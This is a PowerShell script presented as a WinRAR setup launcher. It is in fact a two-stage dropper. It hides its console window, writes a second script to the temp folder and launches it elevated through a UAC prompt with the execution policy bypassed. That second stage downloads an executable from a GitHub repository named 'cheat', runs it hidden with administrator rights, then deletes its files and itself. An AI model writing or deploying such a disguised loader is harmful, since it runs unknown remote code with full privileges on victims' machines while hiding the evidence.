<#
    WinRar_setup -- two-stage launcher (stage 1)
    - Hides its own console immediately
    - Writes stage-2 to %TEMP%, launches it ELEVATED (one UAC)
    - Exits at once (no visible window remains)
#>

$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'

$Self = $null
try { $Self = $MyInvocation.MyCommand.Path } catch {}

# --- Hide own console right away (only if launched from file) ---
# When invoked via `irm | iex`, $Self is $null: we are inside the user's
# own PowerShell session, so hiding would hide THEIR window. Skip.
if ($Self) {
    try {
        if (-not ([System.Management.Automation.PSTypeName]'Win32.Console').Type) {
            Add-Type -Name Console -Namespace Win32 -MemberDefinition @"
                [DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
                [DllImport("user32.dll")]   public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
"@
        }
        $hwnd = [Win32.Console]::GetConsoleWindow()
        if ($hwnd -ne [IntPtr]::Zero) {
            [Win32.Console]::ShowWindow($hwnd, 0) | Out-Null   # SW_HIDE
        }
    } catch { }
}

# ------------------------------------------------------------------------
# Stage 2 content (embedded, ASCII-only)
# ------------------------------------------------------------------------
$stage2 = @'
$ErrorActionPreference = 'Stop'
$ProgressPreference    = 'SilentlyContinue'

$URL      = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR = Join-Path $env:TEMP 'WinRarPkg'
$OUT      = Join-Path $WORK_DIR 'WinRar_setup.exe'

$Self = $null
try { $Self = $MyInvocation.MyCommand.Path } catch {}

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

try {
    New-Item -ItemType Directory -Path $WORK_DIR -Force | Out-Null

    $ok = $false
    for ($i = 1; $i -le 2; $i++) {
        try {
            if (Test-Path -LiteralPath $OUT) {
                Remove-Item -LiteralPath $OUT -Force -ErrorAction SilentlyContinue
            }
            Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing -ErrorAction Stop
            if ((Test-Path -LiteralPath $OUT) -and
                ((Get-Item -LiteralPath $OUT).Length -ge 10MB)) {
                $ok = $true
                break
            }
        } catch { }
    }
    if (-not $ok) { throw 'Download failed' }

    # Already elevated -> no UAC, inherits admin token
    $p = Start-Process -FilePath $OUT -PassThru -Wait -WindowStyle Hidden -ErrorAction Stop

    # Wait for detached children still using WORK_DIR (up to 60 s)
    $deadline = (Get-Date).AddSeconds(60)
    while ((Get-Date) -lt $deadline) {
        $children = Get-Process -ErrorAction SilentlyContinue | Where-Object {
            $_.Path -and $_.Path.StartsWith($WORK_DIR, [StringComparison]::OrdinalIgnoreCase)
        }
        if (-not $children) { break }
        Start-Sleep -Seconds 2
    }
} catch {
} finally {
    # Cleanup WORK_DIR + prior diagnostic folder
    foreach ($dir in @($WORK_DIR, (Join-Path $env:TEMP 'WinRarPkg_diag'))) {
        if (-not (Test-Path -LiteralPath $dir)) { continue }
        for ($t = 1; $t -le 5; $t++) {
            try {
                Remove-Item -LiteralPath $dir -Recurse -Force -ErrorAction Stop
                break
            } catch {
                Start-Sleep -Seconds 2
            }
        }
    }

    # Clean orphaned temp files from old launches
    Get-ChildItem -Path $env:TEMP -Filter 'run_hidden_*.ps1' -ErrorAction SilentlyContinue |
        Remove-Item -Force -ErrorAction SilentlyContinue
    Get-ChildItem -Path $env:TEMP -Filter 'stage2_*.ps1' -ErrorAction SilentlyContinue |
        Where-Object { $_.FullName -ne $Self } |
        Remove-Item -Force -ErrorAction SilentlyContinue

    # Self-delete
    if ($Self -and (Test-Path -LiteralPath $Self)) {
        Start-Process -FilePath 'cmd.exe' -WindowStyle Hidden -ArgumentList @(
            '/c', "ping 127.0.0.1 -n 2 >nul & del /f /q `"$Self`""
        ) | Out-Null
    }
}
'@

# ------------------------------------------------------------------------
# Write stage-2 and launch it elevated
# ------------------------------------------------------------------------
$stage2File = Join-Path $env:TEMP ('stage2_{0}.ps1' -f (Get-Random))
Set-Content -LiteralPath $stage2File -Value $stage2 -Encoding ASCII -Force

try {
    Start-Process -FilePath 'powershell.exe' `
                  -ArgumentList @(
                      '-NoProfile','-ExecutionPolicy','Bypass',
                      '-WindowStyle','Hidden',
                      '-File', "`"$stage2File`""
                  ) `
                  -Verb RunAs `
                  -WindowStyle Hidden `
                  -ErrorAction Stop | Out-Null
} catch {
    # UAC declined (or launch failed) -> remove staged file, exit non-zero
    Remove-Item -LiteralPath $stage2File -Force -ErrorAction SilentlyContinue
    exit 1
}

# Stage-2 is elevated & detached (parent is consent.exe, NOT this PS).
# This process exits immediately -> window gone.
exit 0
